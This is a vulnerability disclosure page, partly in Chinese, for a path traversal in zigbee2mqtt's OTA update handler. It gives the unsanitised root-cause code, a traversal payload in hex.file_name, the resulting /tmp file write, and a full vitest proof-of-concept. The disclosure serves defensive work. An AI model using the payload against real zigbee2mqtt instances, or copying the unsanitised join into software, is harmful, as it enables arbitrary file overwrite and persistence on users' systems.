# zigbee2mqtt — OTA update hex.file_name path traversal, arbitrary file write (CAN-2026-2045587)

**MITRE CAN:** CAN-2026-2045587
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

---

## Finding writeup

```
# CAN-2026-2045587 — zigbee2mqtt OTA update hex.file_name 路径穿越（任意文件写）

> 目标：Koenkk/zigbee2mqtt（master，≤2.6.1）
> 类型：CWE-22 Path Traversal（OTA 固件写入路径未清洗）
> 提交：MITRE CNA-LR **CAN-2026-2045587**（2026-11-26 提交成功，Reserved 表已消失）
> 厂商通报：koenkanters94@gmail.com（2026-11-26，第二封同线程，Sent 核实）
> 公开证明：https://github.com/waterhunter2000-svg/vulnerability-reports/issues/16（评论追加，匿名 200）

## 根因
`lib/extension/otaUpdate.ts` `writeFirmwareHexToDataDir()`：
```ts
const baseDir = dataDir.joinPath("ota");
const filePath = join(baseDir, fileName);   // fileName = payload.hex.file_name，无任何清洗
writeFileSync(filePath, Buffer.from(hex, "hex"));
```
`bridge/request/device/ota_update/update` 请求里 `hex.file_name` 可含 `../` → 写出 OTA dataDir。

## 运行时复现（master，vitest，真实文件系统）
```json
{"id": "bulb", "hex": {"data": "50574e",
  "file_name": "../../../../../../../../tmp/ota_pwn_proof.txt"}}
```
结果：
```
$ xxd /tmp/ota_pwn_proof.txt
5057 4e     ("PWN")
```
写入发生在 `updateOta()` 之前——即使设备/固件无法继续更新，写文件已经完成。

## 影响
以 z2m 进程权限任意路径写文件：覆盖 configuration.yaml/database.db、植入 cron/启动项内容、破坏系统文件。与 CAN-2026-2045517（鉴权绕过）组合时为**未授权**任意文件写。

## 查重
- NVD `zigbee2mqtt`：仅 CVE-2026-71279（extension/save 穿越，externalJS.ts——**不同 sink**，且 master 仍未修）
- 仓库 issues/advisories：无 OTA hex.file_name 相关条目

## 关联
- CAN-2026-2045517（同仓鉴权绕过）：本 sink 与其组合为未授权任意文件写
- CVE-2026-71279：同 gate 的兄弟 sink，**master 未修复**——已在厂商邮件中一并指出

## 文件
| 文件 | 说明 |
|---|---|
| poc_ota_traversal.test.ts | 运行时 PoC（断言 /tmp/ota_pwn_proof.txt 存在且内容=PWN） |
```

## PoC test

```typescript
// PoC: OTA hex.file_name 路径穿越 —— 任意文件写（真实写入 /tmp）
import {afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi} from "vitest";
import * as data from "../mocks/data";
import {mockLogger} from "../mocks/logger";
import {events as mockMQTTEvents, mockMQTTPublishAsync} from "../mocks/mqtt";
import * as mockSleep from "../mocks/sleep";
import {flushPromises} from "../mocks/utils";
import {devices} from "../mocks/zigbeeHerdsman";

import {existsSync, readFileSync, rmSync} from "node:fs";
import {stringify} from "../../lib/util/stringify";
import {Controller} from "../../lib/controller";
import * as settings from "../../lib/util/settings";

const PROOF = "/tmp/ota_pwn_proof.txt";

describe("PoC: OTA hex.file_name traversal", () => {
    let controller: Controller;

    beforeAll(async () => {
        vi.useFakeTimers();
        mockSleep.mock();
        data.writeDefaultConfiguration();
        settings.reRead();
        controller = new Controller(vi.fn(), vi.fn());
        await controller.start();
        await flushPromises();
    });

    afterAll(async () => {
        mockSleep.restore();
        await controller?.stop();
        await flushPromises();
        vi.useRealTimers();
        rmSync(data.mockDir, {force: true, recursive: true});
    });

    beforeEach(async () => {
        const extension = controller.getExtension("OTAUpdate")! as any;
        extension.clearState?.();
        await vi.advanceTimersByTimeAsync(10000);
        mockMQTTPublishAsync.mockClear();
        mockLogger.error.mockClear();
        if (existsSync(PROOF)) rmSync(PROOF, {force: true});
        devices.bulb.updateOta?.mockImplementationOnce(
            async (_source: unknown) => [{fileVersion: 1}],
        );
    });

    afterEach(async () => {
        await flushPromises();
        await vi.advanceTimersByTimeAsync(5100);
    });

    it("hex.file_name=../../../../…/tmp/ota_pwn_proof.txt 逃逸 dataDir 任意写", async () => {
        const traversed = "../../../../../../../../tmp/ota_pwn_proof.txt";
        mockMQTTEvents.message(
            "zigbee2mqtt/bridge/request/device/ota_update/update",
            stringify({id: "bulb", hex: {data: "50574e", file_name: traversed}}),
        );
        await flushPromises();
        await vi.advanceTimersByTimeAsync(5100);

        expect(existsSync(PROOF)).toBe(true);
        expect(readFileSync(PROOF).toString("hex")).toBe("50574e"); // 'PWN'
    });
});
```
